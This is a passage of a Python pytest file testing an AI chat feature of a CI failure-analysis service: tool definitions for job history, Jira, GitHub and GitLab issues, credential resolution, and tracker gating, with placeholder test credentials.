"""Tests for the chat feature."""

import asyncio
import contextlib
import logging
import os
import time
from pathlib import Path
from types import SimpleNamespace
from typing import Any, ClassVar
from unittest.mock import AsyncMock, call, patch

import httpx
import pytest
from pi_sidecar_client import AIResult

from rootcoz import ai_client, storage

# Import-time capture: conftest's autouse fixture rebinds
# ``rootcoz.ai_client.call_ai`` to its deny mock, and these tests must drive the
# real chat call through the real prompt path.
from rootcoz.ai_client import call_ai as _real_call_ai_for_turns
from rootcoz.config import Settings
from rootcoz.engine.chat import (
    build_admin_custom_tools,
    build_admin_system_prompt,
    build_analysis_history_tools,
    build_chat_custom_tools,
)
from rootcoz.models import ChatInitRequest
from rootcoz.sources.jenkins_source import _extract_build_params
from tests.conftest import (
    MACHINE_GLOBAL_ARTIFACT_ROOT,
    capture_main_logs,
    principal_state,
)

_TEST_ADMIN_KEY = "test-admin-key-16chars"  # pragma: allowlist secret
_TEST_ENCRYPTION_KEY = "test-encryption-key-for-hmac"  # pragma: allowlist secret
_ADMIN_AUTH_HEADERS = {"Authorization": f"Bearer {_TEST_ADMIN_KEY}"}


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------


@pytest.fixture
def mock_settings(temp_db_path: Path):
    """Mock settings for endpoint tests."""
    env = {
        "JENKINS_URL": "https://jenkins.example.com",
        "JENKINS_USER": "testuser",
        "JENKINS_PASSWORD": "testpassword",  # pragma: allowlist secret
        "DB_PATH": str(temp_db_path),
        "ADMIN_KEY": _TEST_ADMIN_KEY,  # pragma: allowlist secret
        "ROOTCOZ_ENCRYPTION_KEY": _TEST_ENCRYPTION_KEY,  # pragma: allowlist secret
    }
    with patch.dict(os.environ, env, clear=True):
        from rootcoz.config import clear_settings_cache

        clear_settings_cache()
        try:
            yield
        finally:
            clear_settings_cache()


@pytest.fixture
def test_client(mock_settings, temp_db_path: Path):
    """Create a test client with admin auth."""
    with patch.object(storage, "DB_PATH", temp_db_path):
        from starlette.testclient import TestClient

        from rootcoz import ai_client
        from rootcoz.main import app

        ai_client.update_model_catalog(
            [
                {"provider": "claude", "id": "sonnet-4"},
                {"provider": "cli-cursor", "id": "composer-1"},
                {"provider": "cursor", "id": "composer-1"},
            ]
        )
        with TestClient(app, headers=_ADMIN_AUTH_HEADERS) as client:
            yield client
        ai_client.update_model_catalog(None)


@pytest.fixture
async def setup_test_db(temp_db_path: Path):
    """Set up a test database with the path patched."""
    with patch.object(storage, "DB_PATH", temp_db_path):
        await storage.init_db()
        yield temp_db_path


# ---------------------------------------------------------------------------
# build_system_prompt tests
# ---------------------------------------------------------------------------


class TestBuildAnalysisHistoryTools:
    """Tests for build_analysis_history_tools (analysis history, no prompt tokens)."""

    def test_expected_tool_names(self):
        tools = build_analysis_history_tools(
            server_url="http://localhost:8700",
            auth_token="secret-tok",
            job_id="job-1",
        )
        assert [t["name"] for t in tools] == [
            "get_failure_history",
            "search_error_signature",
            "get_classification_history",
            "get_job_history_stats",
            "classify_test_pattern",
        ]

    def test_auth_only_in_http_headers(self):
        tools = build_analysis_history_tools(
            server_url="http://localhost:8700/",
            auth_token="secret-tok",
            job_id="job-1",
        )
        for tool in tools:
            assert tool["http"]["headers"]["Authorization"] == "Bearer secret-tok"
            assert "secret-tok" not in tool["description"]
            assert "secret-tok" not in tool["name"]

    def test_exclude_job_id_baked_in(self):
        tools = build_analysis_history_tools(
            server_url="http://localhost:8700",
            auth_token="tok",
            job_id="exclude-me",
        )
        hist = next(t for t in tools if t["name"] == "get_failure_history")
        assert hist["http"]["query_params"]["exclude_job_id"] == "exclude-me"
        assert hist["http"]["query_params"]["job_name"] == "{job_name}"
        assert hist["parameters"]["required"] == ["test_name", "job_name"]
        classify = next(t for t in tools if t["name"] == "classify_test_pattern")
        assert classify["http"]["body_template"]["job_id"] == "exclude-me"
        assert classify["http"]["body_template"]["source"] == "ai"
        assert "MANDATORY for every analyzed test" in classify["description"]
        assert (
            "including tests with human root-cause classifications"
            in classify["description"]
        )
        assert (
            "unless a human user already classified it" not in classify["description"]
        )

    def test_shared_history_url_and_auth_shape_with_chat(self):
        """Chat and analysis share the same endpoint + bearer header shape."""
        analysis = build_analysis_history_tools(
            server_url="http://localhost:8700",
            auth_token="tok",
            job_id="job-a",
        )
        chat = build_chat_custom_tools(
            server_url="http://localhost:8700",
            auth_token="tok",
            job_id="job-a",
        )
        a_hist = next(t for t in analysis if t["name"] == "get_failure_history")
        c_hist = next(t for t in chat if t["name"] == "get_failure_history")
        assert a_hist["http"]["url"] == c_hist["http"]["url"]
        assert a_hist["http"]["method"] == c_hist["http"]["method"] == "GET"
        assert a_hist["http"]["headers"] == c_hist["http"]["headers"]

        a_cls = next(t for t in analysis if t["name"] == "get_classification_history")
        c_cls = next(t for t in chat if t["name"] == "get_classification_history")
        assert a_cls["http"]["url"] == c_cls["http"]["url"]
        assert a_cls["http"]["headers"] == c_cls["http"]["headers"]
        from rootcoz.storage import AI_SYSTEM_USERNAME

        assert AI_SYSTEM_USERNAME in a_cls["description"]
        for desc in (a_cls["description"], c_cls["description"]):
            assert "error_signature" in desc
            assert "error_signature_v2" in desc
            assert "is_carried_forward" in desc
        assert "Never override user classifications." not in a_cls["description"]


def _chat_tools(**kw):
    return build_chat_custom_tools(
        server_url=kw.pop("server_url", "http://localhost:8000"),
        auth_token=kw.pop("auth_token", "tok"),
        job_id=kw.pop("job_id", "j1"),
        **kw,
    )


def _admin_tools(**kw):
    return build_admin_custom_tools(
        server_url=kw.pop("server_url", "http://localhost:8000"),
        auth_token=kw.pop("auth_token", "tok"),
        **kw,
    )


class TestBuildChatCustomTools:
    """Tests for build_chat_custom_tools."""

    def test_base_tools_shape_auth_and_job_id(self):
        tools = _chat_tools(auth_token="my-secret-token", job_id="my-job-42")
        by_name = {t["name"]: t for t in tools}
        assert {
            "get_job_result",
            "get_job_comments",
            "get_job_tests",
            "get_failure_history",
            "get_classification_history",
        }.issubset(by_name)
        assert not (
            {
                "search_jira",
                "search_github_issues",
                "create_github_issue",
                "create_jira_issue",
            }
            & set(by_name)
        )
        assert all(
            t["http"]["headers"]["Authorization"] == "Bearer my-secret-token"
            for t in tools
        )
        assert "my-job-42" in by_name["get_job_result"]["http"]["url"]
        assert "my-job-42" in by_name["get_job_comments"]["http"]["url"]

        jt = by_name["get_job_tests"]
        assert jt["http"]["query"] == {
            "status": "{status}",
            "offset": "{offset}",
            "limit": "{limit}",
        }
        assert "status" in jt["parameters"]["properties"]
        assert "status" not in jt["parameters"].get("required", [])

        hist = by_name["get_failure_history"]
        assert hist["parameters"]["required"] == ["test_name", "job_name"]
        assert "{test_name}" in hist["http"]["url"]
        assert hist["http"]["query_params"]["job_name"] == "{job_name}"
        assert hist["http"]["method"] == "GET"

        cls = by_name["get_classification_history"]
        assert cls["parameters"]["required"] == ["test_name"]
        assert "job_id" not in cls["parameters"]["properties"]
        assert cls["http"]["query_params"]["test_name"] == "{test_name}"
        assert "job_id" not in cls["http"]["query_params"]

    @pytest.mark.parametrize(
        ("kwargs", "auth", "suffix", "has_fields"),
        [
            (
                {"jira_server_url": "https://j.example", "jira_token": "pat"},
                "Bearer pat",
                "/rest/api/2/search",
                True,
            ),
            (
                {
                    "jira_cloud_url": "https://j.corp.example",
                    "jira_email": "u@example.com",
                    "jira_token": "tok",
                },
                "Basic ",
                "/rest/api/3/search/jql",
                False,
            ),
            ({"jira_server_url": "https://j.example"}, None, None, None),
            ({"jira_token": "ATOA-tok"}, None, None, None),
            ({"jira_token": "ATST-tok"}, None, None, None),
        ],
    )
    def test_jira_tool_variants(self, kwargs, auth, suffix, has_fields):
        by_name = {t["name"]: t for t in _chat_tools(**kwargs)}
        if auth is None:
            assert "search_jira" not in by_name and "get_jira_issue" not in by_name
        else:
            assert "get_jira_issue" in by_name
            s = by_name["search_jira"]
            assert s["http"]["headers"]["Authorization"].startswith(auth)
            assert s["http"]["url"].endswith(suffix)
            assert ("fields" in s["http"]["query_params"]) is has_fields

    @pytest.mark.parametrize(
        ("kwargs", "expect_gh", "total"),
        [
            ({"github_token": "gh-tok", "github_repo": "org/repo"}, True, 7),
            ({"github_token": "gh-tok"}, False, 5),
            (
                {
                    "jira_server_url": "https://j.example",
                    "jira_token": "j-tok",
                    "github_token": "gh-tok",
                    "github_repo": "org/repo",
                    "tracker_targets": ("github", "jira"),
                },
                True,
                12,
            ),
        ],
    )
    def test_github_and_all_tools(self, kwargs, expect_gh, total):
        tools = _chat_tools(**kwargs)
        by_name = {t["name"]: t for t in tools}
        assert len(tools) == total and ("search_github_issues" in by_name) is expect_gh
        if expect_gh:
            assert "get_github_issue" in by_name
            assert (
                "org/repo"
                in by_name["search_github_issues"]["http"]["query_params"]["q"]
            )


class TestResolveChatCredentials:
    """_resolve_chat_credentials: user-scoped, per-method Jira resolution.

    Covers the OAuth completion order (cloud ID from the site URL), the
    failed-selection sentinel (no silent switch to the user's other
    stored credential), and ATOA secrets saved in the regular field.
    """

    @staticmethod
    def _make_settings(**overrides):
        """Build Settings under a cleared environment (no host leakage)."""
        from rootcoz.config import Settings

        with patch.dict(os.environ, {}, clear=True):
            return Settings(_env_file=None, **overrides)

    @pytest.fixture(autouse=True)
    def _isolate_jira_caches(self):
        """Cloud-ID and minted-token caches are in-process."""
        import rootcoz.jira as jira_module

        jira_module._cloud_id_cache.clear()
        jira_module._sa_token_cache.clear()
        yield
        jira_module._cloud_id_cache.clear()
        jira_module._sa_token_cache.clear()

    async def _resolve(self, monkeypatch, settings, user_tokens):
        from rootcoz import main as main_module

        async def fake_get_user_tokens(username):
            return user_tokens

        monkeypatch.setattr(main_module, "get_settings", lambda: settings)
        monkeypatch.setattr(storage, "get_user_tokens", fake_get_user_tokens)
        return await main_module._resolve_chat_credentials({}, "alice")

    async def test_atoa_secret_in_regular_field_builds_oauth_connection(
        self, monkeypatch
    ):
        """An ATOA secret saved as jira_token routes to oauth, not basic/pat."""
        import rootcoz.jira as jira_module

        settings = self._make_settings(
            atlassian_oauth_client_id="test-client-id",
            atlassian_oauth_cloud_id="cloud-id-1",
        )
        tokens = {
            "jira_email": "user@example.com",
            "jira_token": "ATOA-saved-secret",  # pragma: allowlist secret
            "jira_sa_token": "",
            "github_token": "",
        }
        with patch.object(
            jira_module, "mint_atlassian_access_token", new_callable=AsyncMock
        ) as mint:
            mint.return_value = "minted-token"  # pragma: allowlist secret
            _email, _token, connection, _gh, _repo = await self._resolve(
                monkeypatch, settings, tokens
            )
        assert connection is not None
        assert connection.mode == "sa"
        assert connection.api_base.endswith("/cloud-id-1")
        assert connection.headers["Authorization"] == "Bearer minted-token"
        # The saved secret was minted, never used as a basic/PAT bearer
        mint.assert_awaited_once_with("test-client-id", "ATOA-saved-secret", True)

    async def test_atst_token_in_regular_field_builds_atst_connection(
        self, monkeypatch
    ):
        """An ATST token saved as jira_token routes to atst, not basic/pat."""
        settings = self._make_settings(
            atlassian_oauth_client_id="test-client-id",
            atlassian_oauth_cloud_id="cloud-id-1",
        )
        tokens = {
            "jira_email": "user@example.com",
            "jira_token": "ATST-saved-token",  # pragma: allowlist secret
            "jira_sa_token": "",
            "github_token": "",
        }
        _email, _token, connection, _gh, _repo = await self._resolve(
            monkeypatch, settings, tokens
        )
        assert connection is not None
        assert connection.mode == "atst"
        assert connection.api_base.endswith("/cloud-id-1")
        # The ATST token itself is the Bearer — no email/basic pairing
        assert connection.headers["Authorization"] == "Bearer ATST-saved-token"
        # The completed connection yields Jira chat tools
        tools = build_chat_custom_tools(
            server_url="http://localhost:8000",
            auth_token="tok",
            job_id="j1",
            jira_connection=connection,
        )
        assert "search_jira" in [t["name"] for t in tools]

    async def test_oauth_without_cloud_id_completes_from_site_url(self, monkeypatch):
        """OAuth + site URL + no cloud ID: completion resolves it (Finding 6)."""
        import rootcoz.jira as jira_module

        settings = self._make_settings(
            atlassian_oauth_client_id="test-client-id",
            atlassian_oauth_cloud_id="",
            jira_site_url="https://myorg.atlassian.net",
        )
        tokens = {
            "jira_email": "",
            "jira_token": "",
            "jira_sa_token": "ATOA-sa-secret",  # pragma: allowlist secret
            "github_token": "",
        }
        with (
            patch.object(
                jira_module,
                "resolve_jira_cloud_id",
                new_callable=AsyncMock,
                return_value="resolved-cloud-id",
            ) as resolve_cloud_id,
            patch.object(
                jira_module,
                "mint_atlassian_access_token",
                new_callable=AsyncMock,
                return_value="minted-token",  # pragma: allowlist secret
            ),
        ):
            _email, _token, connection, _gh, _repo = await self._resolve(
                monkeypatch, settings, tokens
            )
        resolve_cloud_id.assert_awaited_once_with("https://myorg.atlassian.net", True)
        assert connection is not None
        assert connection.mode == "sa"
        assert connection.api_base.endswith("/resolved-cloud-id")
        # The completed connection yields Jira chat tools
        tools = build_chat_custom_tools(
            server_url="http://localhost:8000",
            auth_token="tok",
            job_id="j1",
            jira_connection=connection,
        )
        names = [t["name"] for t in tools]
        assert "search_jira" in names
        assert "get_jira_issue" in names

    async def test_oauth_unresolvable_cloud_id_blocks_jira_tools(self, monkeypatch):
        """OAuth + site URL but the cloud ID stays unresolvable → no tools."""
        import rootcoz.jira as jira_module

        settings = self._make_settings(
            atlassian_oauth_client_id="test-client-id",
            atlassian_oauth_cloud_id="",
            jira_site_url="https://myorg.atlassian.net",
        )
        tokens = {
            "jira_email": "",
            "jira_token": "",
            "jira_sa_token": "ATOA-sa-secret",  # pragma: allowlist secret
            "github_token": "",
        }
        with patch.object(
            jira_module,
            "resolve_jira_cloud_id",
            new_callable=AsyncMock,
            return_value=None,
        ):
            _email, _token, connection, _gh, _repo = await self._resolve(
                monkeypatch, settings, tokens
            )
        # A failed selection is a sentinel (non-None, mode "none") — not None
        assert connection is not None
        assert connection.mode == "none"
        assert connection.api_base == ""
        tools = build_chat_custom_tools(
            server_url="http://localhost:8000",
            auth_token="tok",
            job_id="j1",
            jira_email=tokens["jira_email"],
            jira_token=tokens["jira_token"],
            jira_connection=connection,
        )
        assert "search_jira" not in [t["name"] for t in tools]

    async def test_failed_selected_oauth_does_not_fall_back_to_basic(self, monkeypatch):
        """A failed OAuth selection must not silently switch to basic (Finding 7)."""
        import rootcoz.jira as jira_module
        from rootcoz.jira import JiraOAuthMintError

        settings = self._make_settings(
            atlassian_oauth_client_id="test-client-id",
            atlassian_oauth_cloud_id="cloud-id-1",
        )
        # The user selected the OAuth credential, but ALSO has stored basic
        # credentials — the basic pair must not be used after OAuth fails.
        tokens = {
            "jira_email": "user@example.com",
            "jira_token": "basic-token",  # pragma: allowlist secret
            "jira_sa_token": "ATOA-sa-secret",  # pragma: allowlist secret
            "github_token": "",
        }
        with patch.object(
            jira_module,
            "mint_atlassian_access_token",
            new_callable=AsyncMock,
            side_effect=JiraOAuthMintError("mint failed"),
        ):
            _email, _token, connection, _gh, _repo = await self._resolve(
                monkeypatch, settings, tokens
            )
        # Sentinel, not None: the selection failed, it did not vanish
        assert connection is not None
        assert connection.mode == "none"
        # Chat tool building must not fall back to the stored basic pair
        tools = build_chat_custom_tools(
            server_url="http://localhost:8000",
            auth_token="tok",
            job_id="j1",
            jira_email="user@example.com",
            jira_token="basic-token",
            jira_connection=connection,
        )
        names = [t["name"] for t in tools]
        assert "search_jira" not in names
        assert "get_jira_issue" not in names

    async def test_absent_selection_returns_none(self, monkeypatch):
        """No stored Jira credentials at all → None (not the sentinel)."""
        settings = self._make_settings(jira_cloud_url="https://jira.example.com")
        tokens = {
            "jira_email": "",
            "jira_token": "",
            "jira_sa_token": "",
            "github_token": "",
        }
        _email, _token, connection, _gh, _repo = await self._resolve(
            monkeypatch, settings, tokens
        )
        assert connection is None

    async def test_selected_basic_credentials_resolve(self, monkeypatch):
        """A working basic selection still resolves to a cloud connection."""
        settings = self._make_settings(jira_cloud_url="https://jira.example.com")
        tokens = {
            "jira_email": "user@example.com",
            "jira_token": "basic-token",  # pragma: allowlist secret
            "jira_sa_token": "",
            "github_token": "",
        }
        _email, _token, connection, _gh, _repo = await self._resolve(
            monkeypatch, settings, tokens
        )
        assert connection is not None
        assert connection.mode == "cloud"
        assert connection.api_base == "https://jira.example.com"
        assert connection.auth == ("user@example.com", "basic-token")


class TestBuildAdminCustomTools:
    """Tests for build_admin_custom_tools."""

    def test_admin_tools_names_urls_filters_and_auth(self):
        tools = _admin_tools(auth_token="my-secret-token")
        assert [t["name"] for t in tools] == [
            "db_schema",
            "db_query",
            "get_report_totals",
            "get_classification_overrides",
            "get_issues_created",
            "save_report",
        ]
        by = {t["name"]: t for t in tools}
        assert all(
            t["http"]["headers"]["Authorization"] == "Bearer my-secret-token"
            for t in tools
        )
        assert by["get_report_totals"]["http"]["url"].endswith("/api/reports/totals")
        ov = by["get_classification_overrides"]
        assert ov["http"]["url"].endswith("/api/reports/classification-overrides")
        assert (
            "human_reviewed" in ov["description"]
            and "group_accuracy_pct" in ov["description"]
        )
        assert by["get_issues_created"]["http"]["url"].endswith(
            "/api/reports/issues-created"
        )
        expected = {
            "team",
            "tier",
            "version",
            "from",
            "to",
            "status",
            "tags",
            "limit",
            "offset",
        }
        for name in (
            "get_report_totals",
            "get_classification_overrides",
            "get_issues_created",
        ):
            assert (
                by[name]["http"]["method"] == "GET"
                and by[name]["http"]["query_params"] is True
            )
            assert set(by[name]["parameters"]["properties"]) == expected

    def test_save_report_tool_config(self):
        save = next(t for t in _admin_tools() if t["name"] == "save_report")
        assert save["http"]["method"] == "POST"
        assert save["http"]["url"].endswith("/api/admin-chat/artifacts")
        assert set(save["parameters"]["properties"]) >= {"html_content", "filename"}
        assert save["parameters"]["required"] == ["html_content", "filename"]
        assert save["http"]["body_template"] == {
            "html_content": "{html_content}",
            "filename": "{filename}",
        }


@pytest.fixture
def github_issue_config():
    """Enable GitHub issue creation (the server-side repo config) for a test."""
    from rootcoz.config import clear_settings_cache

    with patch.dict(
        os.environ,
        {
            "TESTS_REPO_URL": "https://github.com/org/repo",
            "GITHUB_TOKEN": "ghp_test",  # pragma: allowlist secret
        },
    ):
        clear_settings_cache()
        yield
        clear_settings_cache()


class TestChatTrackerTargets:
    """Only a tracker the server enables AND the user saved is offered in chat."""

    _NO_JIRA: ClassVar[dict[str, str]] = {
        "jira_server_url": "",
        "jira_cloud_url": "",
        "atlassian_oauth_client_id": "",
        "atlassian_oauth_cloud_id": "",
    }
    _GH: ClassVar[dict[str, str]] = {
        "github_token": "ghp_user"  # pragma: allowlist secret
    }

    @staticmethod
    def _settings(**overrides):
        defaults = {
            "tests_repo_url": "https://github.com/org/repo",
            "jira_server_url": "https://jira.example.com",
            "atlassian_oauth_client_id": "client-id",
            "atlassian_oauth_cloud_id": "cloud-id",
        }
        with patch.dict(os.environ, {}, clear=True):
            return Settings(_env_file=None, **{**defaults, **overrides})

    @pytest.mark.parametrize(
        ("ov", "tok", "repo_ok", "gl_repo_ok", "want", "unavail"),
        [
            ({}, {}, True, True, (), {"gitlab": "server_unconfigured"}),
            ({}, _GH, True, True, ("github",), {}),
            ({"tests_repo_url": ""}, _GH, True, True, ("github",), {}),
            ({"tests_repo_url": ""}, _GH, False, True, (), {"github": "no_repository"}),
            (
                {"enable_github_issues": False},
                _GH,
                True,
                True,
                (),
                {"github": "server_disabled"},
            ),
            (
                {"gitlab_url": "https://gitlab.example.com"},
                {"gitlab_token": "gl"},
                True,
                True,
                ("gitlab",),
                {},
            ),
            (
                {
                    "gitlab_url": "https://gitlab.example.com",
                    "enable_gitlab_issues": False,
                },
                {"gitlab_token": "gl"},
                True,
                True,
                (),
                {"gitlab": "server_disabled"},
            ),
            (
                {"gitlab_url": "https://gitlab.example.com"},
                {},
                True,
                True,
                (),
                {"gitlab": "no_token"},
            ),
            (
                {"gitlab_url": "https://gitlab.example.com"},
                {},
                True,
                False,
                (),
                {"gitlab": "no_repository"},
            ),
            ({}, {"jira_token": "j"}, True, True, ("jira",), {}),
            ({}, {"jira_sa_token": "ATOA-u"}, True, True, ("jira",), {}),
            (
                {},
                {"jira_sa_token": "old"},
                True,
                True,
                (),
                {"jira": "unusable_credential"},
            ),
            (
                {"enable_jira_issues": False},
                {"jira_token": "j"},
                True,
                True,
                (),
                {"jira": "server_disabled"},
            ),
        ],
    )
    def test_chat_tracker_state_matrix(
        self, ov, tok, repo_ok, gl_repo_ok, want, unavail
    ):
        from rootcoz.main import _chat_tracker_state

        targets, unavailable = _chat_tracker_state(
            self._settings(**ov),
            tok,
            github_repo_available=repo_ok,
            gitlab_repo_available=gl_repo_ok,
        )
        assert targets == want
        assert set(targets).isdisjoint(unavailable)
        assert set(targets) | set(unavailable) == {"github", "gitlab", "jira"}
        assert all(unavailable[k] == v for k, v in unavail.items())
        if want == ("jira",):
            names = [t["name"] for t in _chat_tools(tracker_targets=targets)]
            assert "create_jira_issue" in names and "create_github_issue" not in names

    def test_chat_tracker_gate_returns_400_with_actor_specific_detail(self):
        from rootcoz.main import _chat_tracker_gate

        cloud = {
            "jira_auth_mode": "basic",
            "jira_cloud_url": "https://x.atlassian.net",
            "jira_server_url": "",
        }
        cases = [
            (
                "github",
                {"tests_repo_url": ""},
                self._GH,
                False,
                True,
                False,
                "no_repository",
                "ask an administrator",
                "TESTS_REPO_URL",
            ),
            (
                "github",
                {},
                self._GH,
                False,
                True,
                True,
                "no_run_repository",
                "run",
                "TESTS_REPO_URL",
            ),
            (
                "gitlab",
                {"gitlab_url": ""},
                {"gitlab_token": "gl"},
                True,
                True,
                False,
                "server_unconfigured",
                "Server Settings",
                "Profile Settings",
            ),
            (
                "gitlab",
                {"gitlab_url": "https://gitlab.example.com"},
                {},
                True,
                False,
                False,
                "no_repository",
                "GitLab",
                "Profile Settings",
            ),
            (
                "gitlab",
                {"gitlab_url": "https://gitlab.example.com"},
                {},
                True,
                False,
                True,
                "no_run_repository",
                "GitLab",
                "TESTS_REPO_URL",
            ),
            (
                "jira",
                self._NO_JIRA,
                {"jira_token": "pat"},
                True,
                True,
                False,
                "server_unconfigured",
                "Server Settings",
                "Profile Settings",
            ),
            (
                "jira",
                self._NO_JIRA,
                {"jira_sa_token": "old"},
                True,
                True,
                False,
                "server_unconfigured",
                "Server Settings",
                "Profile Settings",
            ),
            (
                "jira",
                cloud,
                {"jira_token": "pat"},
                True,
                True,
                False,
                "unusable_credential",
                "",
                "Server Settings",
            ),
        ]
        for tracker, ov, tok, repo_ok, gl_repo_ok, job_chat, reason, inc, exc in cases:
            got, refusal = _chat_tracker_gate(
                tracker,
                self._settings(**ov),
                tok,
                github_repo_available=repo_ok,
                gitlab_repo_available=gl_repo_ok,
                job_chat=job_chat,
            )
            assert got == reason and refusal is not None and refusal.status_code == 400
            assert (not inc or inc in refusal.detail) and exc not in refusal.detail


class TestChatIssueTools:
    """The chat model proposes an issue, then files the draft the user approved."""

    def test_issue_tools_in_job_and_admin_chat(self):
        bare = [t["name"] for t in _chat_tools()]
        assert "propose_tracker_issue" not in bare and not any(
            n.startswith("create_") for n in bare
        )
        job_tools = _chat_tools(
            tracker_targets=("github", "gitlab", "jira"),
            issue_repos=("org/tests", "org/lib"),
            gitlab_issue_repos=("team/sub/tests",),
        )
        admin_tools = _admin_tools(
            tracker_targets=("github", "gitlab", "jira"),
            conversation="__admin_chat__",
        )
        for tools, in_job in ((job_tools, True), (admin_tools, False)):
            by = {t["name"]: t for t in tools}
            p = by["propose_tracker_issue"]
            assert p["http"]["method"] == "POST" and p["http"]["url"].endswith(
                "/api/chat-issue/propose"
            )
            assert p["http"]["headers"]["Authorization"] == "Bearer tok"
            assert p["parameters"]["required"] == ["target", "title", "body"]
            assert p["parameters"]["properties"]["target"]["enum"] == [
                "github",
                "gitlab",
                "jira",
            ]
            tmpl = p["http"]["body_template"]
            assert tmpl["conversation"] == ("j1" if in_job else "__admin_chat__")
            assert (tmpl.get("job_id") == "j1") is in_job
            for target in ("github", "gitlab", "jira"):
                tool = by[f"create_{target}_issue"]
                assert tool["http"]["method"] == "POST"
                assert tool["http"]["headers"]["Authorization"] == "Bearer tok"
                assert tool["http"]["url"].endswith("/api/chat-issue")
                assert set(tool["parameters"]["required"]) >= {
                    "title",
                    "body",
                    "confirmation_id",
                    "confirmation_code",
                }
                assert set(tool["parameters"]["properties"]) >= {
                    "title",
                    "body",
                    "confirmation_id",
                    "confirmation_code",
                }
                body = {
                    "target": target,
                    "title": "{title}",
                    "body": "{body}",
                    "confirmation_id": "{confirmation_id}",
                    "confirmation_code": "{confirmation_code}",
                }
                if target in ("github", "gitlab"):
                    body["repo"] = "{repo}"
                    if in_job:
                        body["job_id"] = "j1"
                assert tool["http"]["body_template"] == body
                assert (
                    "replied in this chat with the confirmation code"
                    in (tool["description"])
                )
                if target == "jira":
                    assert "do not choose the Jira project" in tool["description"]
                elif target == "gitlab" and in_job:
                    assert (
                        "team/sub/tests"
                        in (tool["parameters"]["properties"]["repo"]["description"])
                    )

    async def test_refusal_body_reaches_the_model_unchanged(
        self, test_client, github_issue_config
    ):
        _, api_key = await storage.create_user("chat-issue-none")
        with patch("rootcoz.main.create_github_issue") as mock_create:
            resp = test_client.post(
                "/api/chat-issue",
                json={"target": "github", "title": "t", "body": "b"},
                headers={"Authorization": f"Bearer {api_key}"},
            )
        assert resp.status_code == 400
        assert resp.json()["detail"] == (
            "GitHub token is required. Set up your token in Profile Settings."
        )
        mock_create.assert_not_called()

    @pytest.mark.parametrize(
        ("unavail", "inc", "exc"),
        [
            ({"github": "no_token"}, "Profile Settings → add the GitHub token", ""),
            (
                {"jira": "server_disabled"},
                "issue creation is disabled on this server",
                "Profile Settings → add",
            ),
            (
                {"github": "no_run_repository"},
                "this run has no GitHub test repository",
                "TESTS_REPO_URL",
            ),
            (
                {"github": "no_token_no_profile"},
                "Sign in with your own account",
                "Profile Settings → add",
            ),
            (
                {"jira": "unusable_credential"},
                "re-save the Jira credential",
                "Server Settings",
            ),
            ({"jira": "server_unconfigured"}, "Server Settings", ""),
            (
                {"gitlab": "server_disabled"},
                "GitLab: issue creation is disabled on this server",
                "Profile Settings → add",
            ),
            (
                {"gitlab": "server_unconfigured"},
                "GitLab: this server has no usable GitLab configuration",
                "",
            ),
            ({"gitlab": "no_token"}, "Profile Settings → add the GitLab token", ""),
            (
                {"gitlab": "no_run_repository"},
                "this run has no GitLab test repository",
                "TESTS_REPO_URL",
            ),
            (
                {"gitlab": "gitlab_instance_mismatch"},
                "clear and save first before re-entering it",
                "re-save the GitLab credential",
            ),
            (
                {"gitlab": "deployment_credential_refused"},
                "This GitLab token is the server's own deployment credential",
                "this account has no usable",
            ),
            (
                {"github": "deployment_credential_refused"},
                "This GitHub token is the server's own deployment credential",
                "this account has no usable",
            ),
        ],
    )
    def test_prompt_issue_rules_matrix(self, unavail, inc, exc):
        from rootcoz.main import _chat_tracker_state

        prompt = build_admin_system_prompt(_admin_tools(), tracker_unavailable=unavail)
        rules = prompt.split("## Creating Issues")[1]
        assert inc in rules and (not exc or exc not in rules)
        assert "create_gitlab_issue" in rules
        if unavail == {"github": "no_token_no_profile"}:
            _, state = _chat_tracker_state(
                TestChatTrackerTargets._settings(),
                {},
                github_repo_available=True,
                has_profile=False,
            )
            assert state["github"] == "no_token_no_profile"

    def test_job_prompt_lists_allowed_gitlab_issue_repos(self):
        from rootcoz.engine.chat import build_system_prompt

        prompt = build_system_prompt(
            job_name="job",
            build_number=1,
            job_id="j1",
            custom_tools=[],
            gitlab_issue_repos=("team/sub/tests", "team/extra"),
        )
        rules = prompt.split("## Creating Issues")[1]
        assert "team/sub/tests, team/extra" in rules
        assert "`group/project` or `group/subgroup/project`" in rules

    async def test_the_admin_chat_session_prompt_names_the_real_reason(self):
        from rootcoz.engine import chat as chat_mod

        with patch.object(
            chat_mod, "_create_chat_session", AsyncMock(return_value="sid")
        ) as create:
            await chat_mod.init_admin_chat_session(
                ai_provider="p",
                ai_model="m",
                tracker_unavailable={"github": "server_disabled"},
            )
        prompt = create.call_args.kwargs["system_prompt"]
        assert "issue creation is disabled on this server" in prompt
        assert "every tracker this chat can file in is in your tool list" not in prompt


class TestAskedIssueTracker:
    """The trigger half: only a filing request that names a tracker fires."""

    @pytest.mark.parametrize(
        ("message", "expected"),
        [
            ("can you open a GitHub issue for this failure?", "github"),
            ("can you open a GitLab issue for this failure?", "gitlab"),
            ("file a jira ticket about this", "jira"),
            ("Could you create an issue in GitHub?", "github"),
            ("submit a bug report as a Jira ticket", "jira"),
            ("open a Jira ticket or a GitHub issue", "jira"),
            ("GitHub is our source repository; please create a Jira issue", "jira"),
            ("GitHub is blocked for me, file a Jira issue", "jira"),
            ("Jira is blocked for me, file a GitHub issue", "github"),
            ("I need a GitHub issue filed for this failure", "github"),
            (
                "GitHub is irrelevant. Please file a GitHub issue, not a Jira issue.",
                "github",
            ),
            ("Don't open a GitHub issue about this", ""),
            ("I already filed a GitHub issue about this", ""),
            ("I don't have a Jira token, please open a Jira issue", "jira"),
            ("Don't open a GitHub issue. Open a Jira ticket.", "jira"),
            ("why did this test fail?", ""),
            ("open an issue about this", ""),
            ("", ""),
        ],
    )
    def test_it_reads_a_filing_request_that_names_a_tracker(self, message, expected):
        from rootcoz.engine.chat import asked_issue_tracker

        assert asked_issue_tracker(message) == expected


class TestCredentialBlockedIssueNotice:
    """The text the server posts: the cause, the fix and WHO must act."""

    @pytest.mark.parametrize(
        ("tracker", "reason", "expected"),
        [
            (
                "jira",
                "no_token",
                (
                    "No Jira issue can be filed from this chat. Add your Jira API"
                    " token in Profile Settings."
                ),
            ),
            (
                "jira",
                "unusable_credential",
                "Your saved Jira credential was rejected. Re-save it in Profile Settings.",
            ),
            (
                "gitlab",
                "gitlab_instance_mismatch",
                (
                    "Your saved GitLab token is bound to a different GitLab instance "
                    "(or was saved before GITLAB_URL was configured). Save a new GitLab "
                    "token for this instance in Profile Settings (or clear and save first "
                    "before re-entering it)."
                ),
            ),
            (
                "jira",
